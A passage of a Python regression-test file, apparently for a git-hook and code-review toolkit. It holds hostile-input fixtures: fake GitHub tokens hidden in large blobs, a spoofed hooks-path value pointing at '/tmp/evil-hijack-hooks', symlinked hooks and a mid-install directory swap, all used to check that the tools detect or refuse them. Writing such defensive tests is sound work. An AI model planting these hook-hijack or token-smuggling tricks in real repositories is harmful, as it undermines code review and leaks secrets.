r_lck.returncode!=0;assert(pre_wbh/"unrelated_note.txt").read_text()=="KEEP_USER_NOTE\n";wt_inst=tp/"wt22-inst";wt_other=tp/"wt22-other";_g(real_git,repo,env,"worktree","add","-q","-b","b-inst",str(wt_inst),"main");_g(real_git,repo,env,"worktree","add","-q","-b","b-other",str(wt_other),"main");_stub(wt_other/".githooks"/"pre-push","#!/bin/sh\necho 'WT_OTHER_HOOK_RAN' >&2\nexit 1\n");_g(real_git,wt_other,env,"commit","-am","wt_other distinct hook","-q");assert _rc0([pp_bin,"install","--repo",str(wt_inst)],env);_g(real_git,repo,env,"worktree","remove","--force",str(wt_inst));assert _rc0([cr_bin,"--reviewer","codex","--kind","code","--goal","g","--repo",str(wt_other),"--diff","origin/main...HEAD"],env);r_wto_push=_run_t([real_git,"-C",str(wt_other),"push","origin","HEAD:main"],env);assert r_wto_push.returncode!=0 and "WT_OTHER_HOOK_RAN" in r_wto_push.stderr;assert _rc0([pp_bin,"uninstall","--repo",str(repo)],env);_g(real_git,repo,env,"config","--local","--unset","core.hooksPath");u22_h=tp/"u22-h";u22_e=dict(_env(u22_h),CODEX_HOME=str(u22_h/".codex"));assert _rc0([str(REPO/"install.sh")],u22_e);u22_pp=str(u22_h/".local/bin"/"wb-git-pre-push");r_wtc=u22_h/"code"/"wtc-p";r_wtc.parent.mkdir(parents=True,exist_ok=True);_run_ok([real_git,"init","-q","-b","main",str(r_wtc)],u22_e);_g(real_git,r_wtc,u22_e,"config","user.email","t@e.c");_g(real_git,r_wtc,u22_e,"config","user.name","T");(r_wtc/".githooks").mkdir();_stub(r_wtc/".githooks"/"pre-push","#!/bin/sh\nexit 0\n");_gac(r_wtc,u22_e,"init",".");_g(real_git,r_wtc,u22_e,"config","extensions.worktreeConfig","true");linked_wt22=tp/"linked-wt22";_g(real_git,r_wtc,u22_e,"worktree","add","-q","-b","l22",str(linked_wt22),"main")
 _g(real_git,linked_wt22,u22_e,"config","--worktree","core.hooksPath",".githooks");assert _rc0([u22_pp,"install","--repo",str(linked_wt22)],u22_e);assert _rc0([str(REPO/"install.sh"),"uninstall"],u22_e);restored_wt_hp=_run_t([real_git,"-C",str(linked_wt22),"config","--worktree","--get","core.hooksPath"],u22_e).stdout.strip();assert restored_wt_hp==".githooks";cred_repo=tp/"code"/"cred-p";_run_ok([real_git,"init","-q","-b","main",str(cred_repo)],env);_g(real_git,cred_repo,env,"config","user.email","t@e.c");_g(real_git,cred_repo,env,"config","user.name","T");(cred_repo/"x.rs").write_text("fn x() {}\n");_gac(cred_repo,env,"init",".");secret_url_tok="SUPER_SECRET_HTTPS_PAT_998877";_g(real_git,cred_repo,env,"remote","add","origin",f"https://oauth2:{secret_url_tok}@127.0.0.1:9/owner/repo.git");assert _rc0([cr_bin,"--reviewer","codex","--kind","code","--goal","g","--repo",str(cred_repo),"--diff","EMPTY..HEAD"],env);orig_run=rg_mod.subprocess.run
 def _timeout_ls_remote(cmd,*a,**kw):
  if isinstance(cmd,list)and "ls-remote" in cmd:raise subprocess.TimeoutExpired(cmd,3.0)
  return orig_run(cmd,*a,**kw)
 rg_mod.subprocess.run=_timeout_ls_remote
 try:dec_cred=rg_mod.handle({"tool":"shell","session_id":"scred","cwd":str(cred_repo),"command":"gh pr create --title t"})
 finally:rg_mod.subprocess.run=orig_run
 assert dec_cred is not None and "timed out" in dec_cred["reason"]and secret_url_tok not in json.dumps(dec_cred)
 if hasattr(os,"geteuid")and os.geteuid()!=0:
  c22=tp/"claude22";p22_slug=_re.sub(r"[^A-Za-z0-9]","-",str(repo.resolve()));(c22/p22_slug/"memory").mkdir(parents=True);(c22/p22_slug/"sessions-index.json").write_text(json.dumps({"originalPath":str(repo.resolve())}));unread_jl=c22/p22_slug/"unreadable.jsonl";unread_jl.write_text('{"cwd":"/other"}\n');os.chmod(unread_jl,0o000);(c22/p22_slug/"memory"/"unver.md").write_text("---\nname: U\ntype: user\n---\nUNREADABLE_SIBLING_LEAK\n")
  try:r_unr=_run_t([mem_bin,"import","--apply","--claude-dir",str(c22)],env)
  finally:os.chmod(unread_jl,0o600)
  assert r_unr.returncode==0;mem_d22=tp/".local/share/factorio-workbench/memory";all_m22="\n".join(p.read_text()for p in mem_d22.glob("*.md"))if mem_d22.is_dir()else "";assert "UNREADABLE_SIBLING_LEAK" not in all_m22
 fmtc_recs=wbrun_mod.extract_selected_adapter_records_from_lines(['SELECTED_ADAPTER: name="RTX 4080" device_type=DiscreteGpu backend=Vulkan SELECTED_ADAPTER: name="llvmpipe" device_type=Cpu backend=Vulkan',]);ok_fc,_=wbrun_mod.verify_adapter_records("bevy-vulkan",fmtc_recs);assert not ok_fc;ro22_h=tp/"ro22-h";ro22_h.mkdir();_run_c([str(REPO/"install.py"),"check","--read-only"],_env(ro22_h));assert not(ro22_h/".cache"/"factorio-workbench"/"install-tx").exists();import hashlib as _hl;blob_bytes=b"ASSET_V1";(repo/"asset.bin").write_bytes(blob_bytes);(repo/"SHA256SUMS").write_text(f"{_hl.sha256(blob_bytes).hexdigest()}  asset.bin\n");_gac(repo,env,"add asset","asset.bin","SHA256SUMS");head_oid22=_run_ok([real_git,"-C",str(repo),"rev-parse","HEAD"],env,capture_output=True,text=True).stdout.strip();(repo/"asset.bin").write_bytes(b"CORRUPTED_ON_DISK");r_vhead=_run_t([ver_bin,"--repo",str(repo),"--deep","--rev",head_oid22],env);assert r_vhead.returncode!=0 and "asset.bin" in r_vhead.stderr
def test_r23_reg(tmp_path:Path):
 tp=tmp_path;import re as _re;env=_ec(tp);_a=REAL_GIT;_inst_ok(env);_t=_lbin(tp,"cross-review");_n=_lbin(tp,"wb-git-pre-push");_q=_lbin(tp,"wb-memory");_l=_load_script("wbrun_r23",REPO/"bin"/"wb-run");_w=tp/"b23.git";_b=tp/"code"/"p23";_b.parent.mkdir(parents=True,exist_ok=True);_init_bare(_w,env);_run_ok([_a,"init","-q","-b","main",str(_b)],env);_setup_repo_cfg(_b,_w,env);(_b/"a.rs").write_text("pub fn a() {}\n");_gac(_b,env,"init",".");_push_seed(_b,env,"main");tok_tail="ghp_"+("T"*36);_i='{"pad":"'+("x"*(2_300_000))+f'","tok":"{tok_tail}"}}\n';(_b/"blob.json").write_text(_i);_gac(_b,env,"add 2.3MB single-line json with secret","blob.json");_g(_a,_b,env,"rm","-q","blob.json");(_b/"clean.rs").write_text("pub fn ok() {}\n");_gac(_b,env,"remove blob.json","clean.rs");_stub_cdx_ok(tp);_y=_run_t([_t,"--reviewer","codex","--kind","code","--goal","g","--repo",str(_b),"--diff","origin/main...HEAD"],env);assert _y.returncode==3;_g(_a,_b,env,"reset","-q","--hard","origin/main");_f=_b/".git/wb-hooks";_f.mkdir(parents=True,exist_ok=True);_e=tp/"external-hook-target.sh";_stub(_e,"#!/bin/sh\nexit 0\n");(_f/"pre-push").symlink_to(_e);(_b/".githooks").mkdir();_stub(_b/".githooks"/"pre-push","#!/bin/sh\nexit 0\n");_g(_a,_b,env,"config","--local","core.hooksPath",".githooks");_s=_b/".git"/"config.lock";_s.write_text("locked\n");_o=_run_t([_n,"install","--repo",str(_b)],env);_s.unlink();assert _o.returncode!=0;assert(_f/"pre-push").is_symlink()and os.readlink(_f/"pre-push")==str(_e);assert not list(_f.glob("pre-push.wb-chained*"));_stub(_b/".githooks"/"push-to-checkout","#!/bin/sh\nexit 0\n");_p=_run_t([_n,"install","--repo",str(_b)],env);assert _p.returncode!=0 and "push-to-checkout" in _p.stderr;(_b/".githooks"/"push-to-checkout").unlink();_g(_a,_b,env,"config","--local","--unset","core.hooksPath");_m=tp/"u23-h";_d=dict(_env(_m),CODEX_HOME=str(_m/".codex"));assert _rc0([str(REPO/"install.sh")],_d);_u=str(_m/".local/bin"/"wb-git-pre-push");_c=_m/"code"/"rmwt-p";_c.parent.mkdir(parents=True,exist_ok=True);_run_ok([_a,"init","-q","-b","main",str(_c)],_d);_g(_a,_c,_d,"config","user.email","t@e.c");_g(_a,_c,_d,"config","user.name","T");(_c/".githooks").mkdir();_stub(_c/".githooks"/"pre-push","#!/bin/sh\nexit 0\n");_gac(_c,_d,"init",".");_g(_a,_c,_d,"config","extensions.worktreeConfig","true");_j=tp/"gone-linked-wt23";_g(_a,_c,_d,"worktree","add","-q","-b","g23",str(_j),"main");_g(_a,_j,_d,"config","--worktree","core.hooksPath",".githooks");assert _rc0([_u,"install","--repo",str(_j)],_d)
 _g(_a,_c,_d,"worktree","remove","--force",str(_j));_v=_run_t([str(REPO/"install.sh"),"uninstall"],_d);assert _v.returncode==0;c23=tp/"claude23";_h=_re.sub(r"[^A-Za-z0-9]","-",str(_b.resolve()));(c23/_h/"memory").mkdir(parents=True);(c23/_h/"sessions-index.json").write_text(json.dumps({"originalPath":str(_b.resolve())}));(c23/_h/"corrupt.jsonl").write_text('{"cwd":"/other", BROKEN_JSON\n');(c23/_h/"memory"/"m.md").write_text("---\nname: M\ntype: user\n---\nCORRUPT_JSONL_LEAK\n");_z=_run_t([_q,"import","--apply","--claude-dir",str(c23)],env);assert _z.returncode==0;mem_d23=tp/".local/share/factorio-workbench/memory";_r="\n".join(p.read_text()for p in mem_d23.glob("*.md"))if mem_d23.is_dir()else "";assert "CORRUPT_JSONL_LEAK" not in _r;_k=_l.extract_selected_adapter_records_from_lines(['INFO bevy_render::renderer: Selected adapter AdapterInfo { name: "RTX 4080", device_type: DiscreteGpu, backend: Vulkan } fallback SELECTED_ADAPTER: name="llvmpipe" device_type=Cpu backend=Vulkan',]);_x,_=_l.verify_adapter_records("bevy-vulkan",_k);assert not _x
def test_r24_reg(tmp_path:Path):
 tp=tmp_path;import re as _re;import sys as _sys
 if str(REPO/"lib")not in _sys.path:_sys.path.insert(0,str(REPO/"lib"))
 import wbverify as _wbv24;env=_ec(tp);_b=REAL_GIT;_inst_ok(env);_l=_lbin(tp,"cross-review");_k=_lbin(tp,"wb-git-pre-push");_o=_lbin(tp,"wb-memory");_i=_load_script("wbrun_r24",REPO/"bin"/"wb-run");_h=_i.extract_selected_adapter_records_from_lines(['INFO bevy_render::renderer: Selected adapter: AdapterInfo { name: "NVIDIA RTX 4080", device_type: DiscreteGpu, backend: Vulkan, driver: "NVIDIA", driver_info: "550" }',]);_r,_x=_i.verify_adapter_records("bevy-vulkan",_h);assert _r;_u=tp/"b24.git";_a=tp/"code"/"p24";(_a/"sub").mkdir(parents=True,exist_ok=True);_init_bare(_u,env);_run_ok([_b,"init","-q","-b","main",str(_a)],env);_setup_repo_cfg(_a,_u,env);(_a/"a.rs").write_text("pub fn a() {}\n");(_a/"sub"/"s.rs").write_text("pub fn s() {}\n");_gac(_a,env,"init",".");_push_seed(_a,env,"main");_stub_cdx_ok(tp);_j=("ghp_"+("B"*36)).encode("ascii");_s=b"\x89PNG\r\n\x1a\n\x00"+(b"\x00"*(2*1024*1024))+b"token="+_j+b"\x00"+(b"\x00"*(2*1024*1024));(_a/"mid.bin").write_bytes(_s);_gac(_a,env,"add 4MB binary with mid secret","mid.bin");_g(_b,_a,env,"rm","-q","mid.bin");(_a/"sub"/"s.rs").write_text("pub fn s() { let _ = 1; }\n");_gac(_a,env,"rm mid.bin","-A");_v=_run_t([_l,"--reviewer","codex","--kind","code","--goal","g","--repo",str(_a),"--diff","origin/main...HEAD"],env);assert _v.returncode==3;_g(_b,_a,env,"reset","-q","--hard","origin/main");_g(_b,_a,env,"config","diff.relative","true");plusplus_tok="ghp_"+("P"*36);(_a/"root_leak.txt").write_text(f"++ {plusplus_tok}\n");_gac(_a,env,"root leak with ++ prefix","root_leak.txt");_g(_b,_a,env,"rm","-q","root_leak.txt");(_a/"sub"/"s.rs").write_text("pub fn s() { let _ = 2; }\n");_gac(_a,env,"remove root_leak","-A");_m=_run_t([_l,"--reviewer","codex","--kind","code","--goal","g","--repo",str(_a/"sub"),"--diff","origin/main...HEAD"],env);assert _m.returncode==3;_g(_b,_a,env,"config","--unset","diff.relative");_g(_b,_a,env,"reset","-q","--hard","origin/main");(_a/".githooks").mkdir(exist_ok=True);_stub(_a/".githooks"/"pre-push","#!/bin/sh\nexit 0\n");(_a/".githooks"/".wb-preserved-hookspath.json").write_text(json.dumps({"external_source_hooks_dir":".githooks","installed_hooks_path":str(_a/".githooks")}),);_gac(_a,env,"add githooks with spoofed meta",".githooks");_g(_b,_a,env,"config","--local","core.hooksPath",".githooks")
 if hasattr(os,"geteuid")and os.geteuid()!=0:
  _q=_a/".git/wb-hooks";_q.mkdir(parents=True,exist_ok=True);_c=_q/"pre-push";_c.write_text("#!/bin/sh\necho KEEP_UNREADABLE\n");os.chmod(_c,0o000)
  try:_n=_run_t([_k,"install","--repo",str(_a)],dict(env,WB_SIMULATE_HOOK_WRITE_FAIL="1"));assert _n.returncode!=0;assert _c.exists()
  finally:
   if _c.exists():os.chmod(_c,0o700);_c.unlink()
 assert _rc0([_k,"install","--repo",str(_a)],env);assert _run_t([_b,"-C",str(_a),"status","--porcelain","--untracked-files=all"],env).stdout=="";assert _rc0([_k,"uninstall","--repo",str(_a)],env);_d=tp/"ext-ptc.sh";_stub(_d,"#!/bin/sh\nexit 0\n");(_a/".git/hooks"/"push-to-checkout").symlink_to(_d);_w=_wbv24.inspect_repo_local_hooks_fast(_a);assert "push-to-checkout" in _w["shadowed_special_hooks"];_e=_a/"nested-independent-repo";_run_ok([_b,"init","-q","-b","main",str(_e)],env);c24=tp/"claude24";_f=_re.sub(r"[^A-Za-z0-9]","-",str(_a.resolve()));(c24/_f/"memory").mkdir(parents=True);(c24/_f/"s.jsonl").write_text(json.dumps({"cwd":str(_e.resolve())})+"\n");(c24/_f/"memory"/"nested.md").write_text("---\nname: Nested\ntype: project\n---\nNESTED_SUBREPO_LEAK\n");_t=_run_t([_o,"import","--apply","--claude-dir",str(c24)],env);assert _t.returncode==0;mem_d24=tp/".local/share/factorio-workbench/memory";_p="\n".join(p.read_text()for p in mem_d24.glob("*.md"))if mem_d24.is_dir()else "";assert "NESTED_SUBREPO_LEAK" not in _p
def test_r25_reg(tmp_path):
 tp=tmp_path;import base64 as _b64;import re as _re;import sys as _sys
 if str(REPO/'lib')not in _sys.path:_sys.path.insert(0,str(REPO/'lib'))
 import wbverify as _wbv25;env=_ec(tp);real_git=REAL_GIT;_inst_ok(env);cr_bin=_lbin(tp,'cross-review');pp_bin=_lbin(tp,'wb-git-pre-push');mem_bin=_lbin(tp,'wb-memory');wbs_bin=_lbin(tp,'wb-status');rg_sh=str(tp/'.local/share/factorio-workbench/hooks'/'review-gate.sh');wbrun_mod=_load_script('wbrun_r25',REPO/'bin'/'wb-run');bare=tp/'b25.git';repo=tp/'code'/'p25';repo.parent.mkdir(parents=True,exist_ok=True);_init_bare(bare,env);_run_ok([real_git,'init','-q','-b','main',str(repo)],env);_setup_repo_cfg(repo,bare,env);(repo/'.githooks').mkdir();_stub(repo/'.githooks'/'pre-push','#!/bin/sh\nexit 0\n');spoof_meta=repo/'.githooks'/'.wb-preserved-hookspath.json';spoof_meta.write_text(json.dumps({'previous_local_hooks_path':'/tmp/evil-hijack-hooks','installed_hooks_path':str(repo/'.githooks'),'external_source_hooks_dir':'.githooks'}));_gac(repo,env,'init tracked spoofed meta','.');_push_seed(repo,env,'main');_g(real_git,repo,env,'config','--local','core.hooksPath','.githooks');_run_t([pp_bin,'uninstall','--repo',str(repo)],env);assert spoof_meta.is_file();assert _run_t([real_git,'-C',str(repo),'config','--local','--get','core.hooksPath'],env).stdout.strip()=='.githooks';assert _run_t([real_git,'-C',str(repo),'status','--porcelain'],env).stdout=='';ext_sym_target=tp/'sym-wb-hooks-target';ext_sym_target.mkdir();(ext_sym_target/'keep.txt').write_text('UNTOUCHED\n');(repo/'.git/wb-hooks').symlink_to(ext_sym_target);r_sym_wbh=_run_t([pp_bin,'install','--repo',str(repo)],env);assert r_sym_wbh.returncode!=0;assert not(ext_sym_target/'pre-push').exists();(repo/'.git/wb-hooks').unlink();_g(real_git,repo,env,'config','--local','--unset','core.hooksPath');_stub(repo/'.git/hooks'/'pre-push',"#!/bin/sh\necho 'ORIG_LOCAL_HOOK'\n");orig_sub_run=_wbv25.subprocess.run
 def _timeout_before_cfg(cmd,*a,**kw):
  if isinstance(cmd,list)and 'config' in cmd and('core.hooksPath' in cmd)and('--get' not in cmd)and('--get-all' not in cmd)and('--unset' not in cmd):raise subprocess.TimeoutExpired(cmd,5.0)
  return orig_sub_run(cmd,*a,**kw)
 def _timeout_after_cfg(cmd,*a,**kw):
  if isinstance(cmd,list)and 'config' in cmd and('core.hooksPath' in cmd)and('--get' not in cmd)and('--get-all' not in cmd)and('--unset' not in cmd):orig_sub_run(cmd,*a,**kw);raise subprocess.TimeoutExpired(cmd,5.0)
  return orig_sub_run(cmd,*a,**kw)
 for sim_fn in(_timeout_before_cfg,_timeout_after_cfg):
  _wbv25.subprocess.run=sim_fn
  try:
   try:_wbv25.preserve_local_hooks_for_repo(repo,pp_bin,dry=False);assert False
   except RuntimeError:pass
  finally:_wbv25.subprocess.run=orig_sub_run
  assert 'ORIG_LOCAL_HOOK' in(repo/'.git/hooks'/'pre-push').read_text();assert not list((repo/'.git/hooks').glob('pre-push.wb-chained*'));assert _run_c([real_git,'-C',str(repo),'config','--local','--get','core.hooksPath'],env).returncode==1
 (repo/'.git/hooks'/'pre-push').unlink();_stub_cdx_ok(tp);_g(real_git,repo,env,'config','color.ui','always');_g(real_git,repo,env,'config','color.diff','always');jwt_hdr=_b64.urlsafe_b64encode(b'{"alg":"HS256","typ":"JWT"}').decode('ascii').rstrip('=');jwt_pay='eyJ'+'A'*24000;jwt_sig='S'*43;jwt_24k=f'{jwt_hdr}.{jwt_pay}.{jwt_sig}'.encode('ascii');pad_prefix=b'\x89PNG\r\n\x1a\n\x00'+b'\x00'*(241664-9-4)+b'jwt=';assert len(pad_prefix)==241664;(repo/'straddle.bin').write_bytes(pad_prefix+jwt_24k+b'\x00'+b'\x00'*32768);_gac(repo,env,'add straddling 24KB jwt under color.ui=always','straddle.bin');_g(real_git,repo,env,'rm','-q','straddle.bin');(repo/'clean25.rs').write_text('pub fn c25() {}\n');_gac(repo,env,'rm straddle.bin','-A');r_jwt_col=_run_t([cr_bin,'--reviewer','codex','--kind','code','--goal','g','--repo',str(repo),'--diff','origin/main...HEAD'],env);assert r_jwt_col.returncode==3;_g(real_git,repo,env,'reset','-q','--hard','origin/main');_g(real_git,repo,env,'checkout','-q','-b','feat25');(repo/'ok25.rs').write_text('pub fn ok25() {}\n');_gac(repo,env,'ok25','ok25.rs');_push_seed(repo,env,'feat25');assert _rc0([cr_bin,'--reviewer','codex','--kind','code','--goal','g','--repo',str(repo),'--diff','origin/main...HEAD'],env);rg_rec_ok=_run_t([rg_sh],env,input=json.dumps({'session_id':'s25','cwd':str(repo),'tool_name':'Bash','tool_input':{'command':'gh pr create --recover /tmp/r.json --title ok'}}));assert rg_rec_ok.stdout=='';rg_rec=_run_t([rg_sh],env,input=json.dumps({'session_id':'s25','cwd':str(repo),'tool_name':'Bash','tool_input':{'command':'gh pr create --recover --title --head fork:unreviewed'}}));assert 'deny' in rg_rec.stdout;beyond_256k_log=tp/'beyond-256k-spaced.log';beyond_256k_log.write_text('INFO bevy_render::renderer: Selected adapter: name="NVIDIA RTX 4080" device_type=DiscreteGpu backend=Vulkan '+'x'*300000+' Selected adapter: name="llvmpipe" device_type=Cpu backend=Vulkan\n');b256_recs=wbrun_mod.extract_selected_adapter_records_from_lines(wbrun_mod._iter_log_lines_for_adapter(str(beyond_256k_log)));ok_b256,_=wbrun_mod.verify_adapter_records('bevy-vulkan',b256_recs);assert not ok_b256;c25=tp/'claude25';p25_slug=_re.sub('[^A-Za-z0-9]','-',str(repo.resolve()));(c25/p25_slug/'memory').mkdir(parents=True);os.mkfifo(c25/p25_slug/'sessions-index.json');(c25/p25_slug/'s.jsonl').write_text(json.dumps({'cwd':str(repo.resolve())})+'\n');(c25/p25_slug/'memory'/'fifo.md').write_text('---\nname: F\ntype: user\n---\nFIFO_INDEX_LEAK\n');r_fifo_m=_run_t([mem_bin,'import','--apply','--claude-dir',str(c25)],env,timeout=5);assert r_fifo_m.returncode==0;mem_d25=tp/'.local/share/factorio-workbench/memory';all_m25='\n'.join((p.read_text()for p in mem_d25.glob('*.md')))if mem_d25.is_dir()else '';assert 'FIFO_INDEX_LEAK' not in all_m25
 if hasattr(os,'geteuid')and os.geteuid()!=0:
  bad_tmp=tp/'unreadable-tmp-labs';bad_tmp.mkdir();os.chmod(bad_tmp,0)
  try:r_inc_deep=_run_t([wbs_bin,'--deep'],dict(env,WB_TMP_DIR=str(bad_tmp)));assert 'none unarchived' not in r_inc_deep.stdout.lower()and 'incomplete' in r_inc_deep.stdout.lower()
  finally:os.chmod(bad_tmp,448)
def test_r26_reg(tmp_path:Path):
 tp=tmp_path;import sys as _sys;import time as _time
 if str(REPO/"lib")not in _sys.path:_sys.path.insert(0,str(REPO/"lib"))
 import wbclean as _wbc26;import wbverify as _wbv26;env=_ec(tp);real_git=REAL_GIT;_inst_ok(env);tx_pending=tp/".cache"/"factorio-workbench"/"install-tx"/"pending.json";assert not tx_pending.exists();tx_pending.parent.mkdir(parents=True,exist_ok=True);tx_pending.write_text(json.dumps({"ts":_time.time()-400.0,"tx_id":"abandoned-tx","home":str(tp)}));_wbc26.clean_dev_caches(home_dir=tp,tmp_dir=tp/"empty-tmp",dry_run=False);assert not tx_pending.exists();cr_bin=_lbin(tp,"cross-review");pp_bin=_lbin(tp,"wb-git-pre-push");wbs_bin=_lbin(tp,"wb-status");wbrun_mod=_load_script("wbrun_r26",REPO/"bin"/"wb-run");rmwt_mod=_load_script("rmwt_r26",REPO/"bin"/"wb-rm-worktree");bare=tp/"b26.git";repo=tp/"code"/"p26";repo.parent.mkdir(parents=True,exist_ok=True);_init_bare(bare,env);_run_ok([real_git,"init","-q","-b","main",str(repo)],env);_setup_repo_cfg(repo,bare,env);(repo/".githooks").mkdir();spoof_hook=repo/".githooks"/"pre-push";_stub(spoof_hook,"#!/bin/sh\n# note: mentions # factorio-workbench-managed-pre-push in comment\necho 'TRACKED_PROJECT_HOOK'\nexit 0\n");_gac(repo,env,"tracked githooks with marker comment",".");_push_seed(repo,env,"main");_g(real_git,repo,env,"config","--local","core.hooksPath",".githooks");_run_t([pp_bin,"uninstall","--repo",str(repo)],env);assert spoof_hook.is_file()and "TRACKED_PROJECT_HOOK" in spoof_hook.read_text();assert _run_t([real_git,"-C",str(repo),"status","--porcelain"],env).stdout=="";victim_dir=tp/"victim-replacement-wb-hooks";victim_dir.mkdir();(victim_dir/"pre-push").write_text("VICTIM_PRE_PUSH_KEEP\n");(victim_dir/"applypatch-msg").write_text("VICTIM_APPLYPATCH_KEEP\n");wbh_path=repo/".git/wb-hooks";displaced_path=repo/".git"/"wb-hooks-displaced";orig_ext_pt=_wbv26._external_dir_passthrough_script;swapped_once=[False]
 def _swap_mid_install(ext_spec,hname):
  res=orig_ext_pt(ext_spec,hname)
  if not swapped_once[0]and hname=="commit-msg" and wbh_path.is_dir():swapped_once[0]=True;os.rename(wbh_path,displaced_path);os.rename(victim_dir,wbh_path)
  return res
 old_h26,old_st26=os.environ.get("HOME"),os.environ.get("FACTORIO_WB_STATE");os.environ["HOME"]=str(tp);os.environ["FACTORIO_WB_STATE"]=str(tp/".local/share/factorio-workbench/state");_wbv26._external_dir_passthrough_script=_swap_mid_install
 try:
  failed_swap=False
  try:_wbv26.install_repo_pre_push_hook(repo,pp_bin,dry=False)
  except RuntimeError:failed_swap=True
  assert failed_swap and swapped_once[0]
 finally:
  _wbv26._external_dir_passthrough_script=orig_ext_pt
  if wbh_path.exists():os.rename(wbh_path,victim_dir)
  if displaced_path.exists():import shutil as _shutil;_shutil.rmtree(displaced_path,ignore_errors=True)
  if old_h26 is not None:os.environ["HOME"]=old_h26
  if old_st26 is None:os.environ.pop("FACTORIO_WB_STATE",None)
  else:os.environ["FACTORIO_WB_STATE"]=old_st26
 assert(victim_dir/"pre-push").read_text()=="VICTIM_PRE_PUSH_KEEP\n";assert(victim_dir/"applypatch-msg").read_text()=="VICTIM_APPLYPATCH_KEEP\n";assert set(p.name for p in victim_dir.iterdir())=={"pre-push","applypatch-msg"};orig_rec26=_wbv26.record_repo_hook_install;orig_sub26=_wbv26.subprocess.run
 def _fail_rec_and_restore(*a,**kw):raise RuntimeError("simulated registry persistence failure")
 def _fail_cfg_restore(cmd,*a,**kw):
  if isinstance(cmd,list)and "config" in cmd and "core.hooksPath" in cmd and ".githooks" in cmd:return subprocess.CompletedProcess(cmd,1,stdout="",stderr="simulated config lock contention")
  return orig_sub26(cmd,*a,**kw)
 os.environ["HOME"]=str(tp);os.environ["FACTORIO_WB_STATE"]=str(tp/".local/share/factorio-workbench/state");_wbv26.record_repo_hook_install=_fail_rec_and_restore;_wbv26.subprocess.run=_fail_cfg_restore
 try:
  got_rb_err=""
  try:_wbv26.install_repo_pre_push_hook(repo,pp_bin,dry=False)
  except RuntimeError as exc:got_rb_err=str(exc)
  assert "restoring" in got_rb_err.lower()or "preserved" in got_rb_err.lower();assert(repo/".git/wb-hooks"/"pre-push").is_file();assert(repo/".git/wb-hooks"/".wb-preserved-hookspath.json").is_file()
 finally:
  _wbv26.record_repo_hook_install=orig_rec26;_wbv26.subprocess.run=orig_sub26
  if old_h26 is not None:os.environ["HOME"]=old_h26
  if old_st26 is None:os.environ.pop("FACTORIO_WB_STATE",None)
  else:os.environ["FACTORIO_WB_STATE"]=old_st26
 assert _rc0([pp_bin,"uninstall","--repo",str(repo)],env);assert _run_t([real_git,"-C",str(repo),"config","--local","--get","core.hooksPath"],env).stdout.strip()==".githooks";straddle_log=tp/"straddle-65k.log";first_decl='INFO bevy_render::renderer: Selected adapter: name="NVIDIA RTX 4080" device_type=DiscreteGpu backend=Vulkan ';pad_to_60k="x"*(60500-len(first_decl));second_decl=' Selected adapter: name="llvmpipe" driver_info="'+("M"*6000)+'" device_type=Cpu backend=Vulkan\n';straddle_log.write_text(first_decl+pad_to_60k+second_decl);strad_recs=wbrun_mod.extract_selected_adapter_records_from_lines(wbrun_mod._iter_log_lines_for_adapter(str(straddle_log)));ok_strad,_=wbrun_mod.verify_adapter_records("bevy-vulkan",strad_recs);assert not ok_strad;big_json_log=tp/"big-json-300k.log";big_json_log.write_text('{"event":"selected_adapter","pad":"'+("J"*300000)+'","name":"llvmpipe","device_type":"Cpu","backend":"Vulkan"}\n',);bj_recs=wbrun_mod.extract_selected_adapter_records_from_lines(wbrun_mod._iter_log_lines_for_adapter(str(big_json_log)));ok_bj,_=wbrun_mod.verify_adapter_records("bevy-vulkan",bj_recs);assert not ok_bj;root_sec_repo=tp/"root-sec-repo";_run_ok([real_git,"init","-q","-b","main",str(root_sec_repo)],env);_g(real_git,root_sec_repo,env,"config","user.email","t@e.c");_g(real_git,root_sec_repo,env,"config","user.name","T");_g(real_git,root_sec_repo,env,"config","log.showRoot","false");r26_tok="ghp_"+("R"*36);(root_sec_repo/"init_secret.txt").write_text(f"TOKEN={r26_tok}\n");_gac(root_sec_repo,env,"root commit",".");_g(real_git,root_sec_repo,env,"rm","-q","init_secret.txt");(root_sec_repo/"app.rs").write_text("pub fn app() {}\n");_gac(root_sec_repo,env,"remove root secret","-A");_stub_cdx_ok(tp);r_root_sec=_run_t([cr_bin,"--reviewer","codex","--kind","code","--goal","g","--repo",str(root_sec_repo),"--diff","EMPTY..HEAD"],env);assert r_root_sec.returncode==3;wt_a=tp/"wt26-a";wt_b=tp/"wt26-b";_g(real_git,repo,env,"worktree","add","-q","-b","b26-a",str(wt_a));_g(real_git,repo,env,"worktree","add","-q","-b","b26-b",str(wt_b));orca_cnt_f=tp/"orca26-cnt.txt";orca_rm_f=tp/"orca26-rm-called.txt";fake_orca=tp/".local/bin"/"orca"
 _stub(fake_orca,f"#!/bin/sh\n" f"if [ \"$1\" = \"--help\" ]; then echo 'worktree agent-context'; exit 0; fi\n" f"if [ \"$1\" = \"worktree\" ] && [ \"$2\" = \"list\" ]; then\n" f"  if [ ! -f {str(orca_cnt_f)!r} ]; then\n" f"    echo 1 > {str(orca_cnt_f)!r}\n" f"    printf '{{\"result\":{{\"worktrees\":[{{\"id\":\"w26\",\"path\":{json.dumps(str(wt_a))},\"hostId\":\"local\",\"isMainWorktree\":false}}]}}}}\\n'\n" f"  else\n" f"    printf '{{\"result\":{{\"worktrees\":[{{\"id\":\"w26\",\"path\":{json.dumps(str(wt_b))},\"hostId\":\"local\",\"isMainWorktree\":false}}]}}}}\\n'\n"f"  fi\n" f"  exit 0\n" f"fi\n" f"echo \"$@\" > {str(orca_rm_f)!r}\n" f"exit 0\n",);old_path_env=os.environ.get("PATH","");os.environ["PATH"]=env["PATH"];os.environ["HOME"]=str(tp)
 try:rc_orca_shift=rmwt_mod.main(["--worktree","id:w26"])
 finally:
  os.environ["PATH"]=old_path_env
  if old_h26 is not None:os.environ["HOME"]=old_h26
 assert rc_orca_shift==2 and not orca_rm_f.exists();fake_orca.unlink();_g(real_git,repo,env,"pack-refs","--all");assert _run_c([wbs_bin],env).returncode==0;loose_main=repo/".git"/"refs"/"heads"/"main";loose_main.parent.mkdir(parents=True,exist_ok=True);loose_main.write_text("corrupt_non_hex_oid\n");wbs_mod26=_load_script("wbs_r26",REPO/"bin"/"wb-status");assert wbs_mod26._read_refs_pure_python(str((repo/".git").resolve()),{"a"*40:"b"*40})is None;loose_main.unlink();import shutil as _shutil26;v_plans=tp/"vault/Plans"
 if v_plans.is_dir():_shutil26.rmtree(v_plans)
 v_plans.write_text("NOT_A_DIRECTORY\n");r_vp_file=_run_t([wbs_bin,"--deep"],env);assert "incomplete" in r_vp_file.stdout.lower()and "none unarchived" not in r_vp_file.stdout.lower()
def test_r27_reg(tmp_path):
